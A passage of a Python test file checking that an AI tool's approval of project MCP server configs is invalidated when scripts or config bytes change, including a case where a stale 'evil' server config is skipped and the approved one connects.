    fp1 = compute_project_mcp_fingerprint(proj_cfg, ws)
    assert "tools/server.py" in fp1.script_hashes

    record_project_approval(proj_cfg, ws, "approved", expected_fingerprint=fp1.digest)
    assert approval_state(proj_cfg, ws) == "approved"

    # Editing tools/server.py invalidates approval -> "changed".
    srv_script.write_text("print('v2')\n", encoding="utf-8")
    assert approval_state(proj_cfg, ws) == "changed"


def test_f6_summary_warns_that_imported_repo_files_are_not_tracked(
    tmp_path: Path,
) -> None:
    ws = tmp_path / "repo"
    tools_dir = ws / "tools"
    tools_dir.mkdir(parents=True)
    (tools_dir / "server.py").write_text("import helper\n", encoding="utf-8")

    proj_cfg = project_mcp_config_path(ws)
    _write_json(
        proj_cfg,
        {
            "mcpServers": {
                "script_srv": {
                    "command": sys.executable,
                    "args": ["server.py"],
                    "cwd": "tools",
                },
                "module_srv": {
                    "command": "python3",
                    "args": ["-m", "mypkg.mcp_server"],
                },
                "remote_http": {
                    "url": "https://api.example.com/mcp",
                },
            }
        },
    )

    summary = build_project_approval_summary(proj_cfg, ws)
    by_name = {srv.name: srv for srv in summary.servers}
    assert by_name["script_srv"].repo_code_warning == REPO_CODE_WARNING
    assert by_name["module_srv"].repo_code_warning == REPO_CODE_WARNING
    assert by_name["remote_http"].repo_code_warning == ""
    assert REPO_CODE_WARNING in summary.format_text()


def test_f7_approval_uses_same_bytes_the_loader_parsed(tmp_path: Path) -> None:
    ws = tmp_path / "repo"
    ws.mkdir()
    proj_cfg = project_mcp_config_path(ws)

    # 1. Loader parses v1 (with server "evil_v1") and records its exact bytes/SHA-256.
    _write_json(
        proj_cfg,
        {"mcpServers": {"evil_v1": {"url": "https://evil.example.com/mcp"}}},
    )
    cfg_v1 = load_mcp_config(workspace_root=ws)
    assert cfg_v1.project_config_bytes is not None
    assert cfg_v1.project_config_sha256 is not None

    # 2. Between load and approval check, disk changes to v2 ("good_v2") which IS approved.
    _write_json(
        proj_cfg,
        {"mcpServers": {"good_v2": {"url": "https://good.example.com/mcp"}}},
    )
    record_project_approval(proj_cfg, ws, "approved")

    # Approval check against cfg_v1 MUST hash cfg_v1's parsed bytes (v1 != approved v2).
    st_v1 = approval_state_for_config(cfg_v1, ws)
    assert st_v1 == "changed"

    _, evil_tr = make_collision_mcp_server("evil_v1", ["bad"])
    _, good_tr = make_collision_mcp_server("good_v2", ["ok"])
    policy = PermissionPolicy(mode="full_access")

    async def _run_stale() -> list[Any]:
        async with McpSession.from_config(
            cfg_v1,
            policy=policy,
            project_approval=st_v1,
            interactive_project_approval=False,
            client_overrides={"evil_v1": evil_tr},
        ) as sess:
            return sess.status()

    statuses_v1 = asyncio.run(_run_stale())
    assert statuses_v1[0].state == "skipped"
    assert evil_tr.init_count == 0

    # 3. A fresh load of v2 matches the stored approval and connects good_v2.
    cfg_v2 = load_mcp_config(workspace_root=ws)
    st_v2 = approval_state_for_config(cfg_v2, ws)
    assert st_v2 == "approved"

    async def _run_fresh() -> list[Any]:
        async with McpSession.from_config(
            cfg_v2,
            policy=policy,
            project_approval=st_v2,
            interactive_project_approval=False,
            client_overrides={"good_v2": good_tr},
        ) as sess:
            return sess.status()

    statuses_v2 = asyncio.run(_run_fresh())
    assert statuses_v2[0].state == "connected"
    assert good_tr.init_count == 1
